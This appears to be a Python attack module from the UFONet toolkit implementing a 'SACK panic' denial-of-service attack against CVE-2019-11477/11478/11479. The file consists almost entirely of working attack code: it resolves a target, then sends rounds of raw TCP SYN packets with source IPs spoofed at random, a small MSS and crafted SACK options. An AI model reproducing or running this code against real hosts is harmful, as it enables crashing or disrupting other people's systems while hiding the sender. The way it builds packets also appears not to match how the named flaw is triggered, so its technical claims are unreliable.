#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
import sys, random
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

ttl = 128

# UFONet TCP Selective Acknowledgement PANIC (SACKPANIC) - CVE-2019-11477/11478/11479
# A TCP stack re-assembles SACK'd segments; with a small MSS and overlapping
# SACK blocks the kernel's skb handling overflows the queue (the "SACK panic")

def randIP():
    return ".".join(map(str, (random.randint(0, 255) for _ in range(4))))

# SACK "permitted" blocks past the end of the (zero) window: the maximal
# overlapping set a Linux SACK-merge would try to re-assemble.
_SACK_LEFT = bytes.fromhex("010a0b0c0d0e0f10111213141516171819")

def _sack_option(offset):
    block = _SACK_LEFT + bytes([0x1a + (offset % 16)])
    return ("SAckOK", block * 2)

def sackpanize(target, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    # parse the target like every other raw-socket mod does
    port = 80
    if target.startswith('http://'):
        target = target.replace('http://', '')
    elif target.startswith('https://'):
        target = target.replace('https://', '')
        port = 443
    if ':' in target and not target.count(':') > 1:
        host_part, port_part = target.rsplit(':', 1)
        if port_part.isdigit():
            target = host_part
            port = int(port_part)
    try:
        ip = resolve_target_ip(target, allow_private=cfg.allow_private)
    except AttackError as _gate:
        print("[Error] [AI] [SACKPANIC] " + str(_gate))
        return
    n = 0
    try:
        for x in range(0, int(rounds)):
            cfg.pace()
            try:
                n = n + 1
                print("[Info] [AI] [SACKPANIC] Firing 'sack panic' ["+str(n)+"] -> [SHOCKING!]")
                src_ip = randIP() # ip source spoofed on each packet sent
                for _offset in (0, 8, 16, 24):
                    options = [('MSS', 536), ('NOP', None), ('WScale', 7),
                               ('NOP', None), ('NOP', None),
                               ('Timestamp', (123456, 0)),
                               _sack_option(_offset)]
                    packet = IP(src=src_ip, dst=ip, ttl=ttl)
                    packet = packet / TCP(sport=RandShort(), dport=port,
                                          flags="S", options=options)
                    try:
                        send(packet, verbose=0) # not using sr1 because no reply is expected
                        print("[Info] [AI] [SACKPANIC] Sack sent to ["+str(ip)+"] -> [PANICKING!]")
                    except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                        print("[Error] [AI] [SACKPANIC] Sack FAILED to be sent -> [PASSING!]")
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [SACKPANIC] Failed to engage with 'sack panic' ["+str(n)+"]")
    except Exception:  # was: bare except
        print("[Error] [AI] [SACKPANIC] Failing to engage... -> Is still target online? -> [Checking!]")

class SACKPANIC(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] TCP Selective Acknowledgement PANIC (SACKPANIC) is ready to fire: [" , rounds, "panics ]")
        sackpanize(target, rounds, cfg)
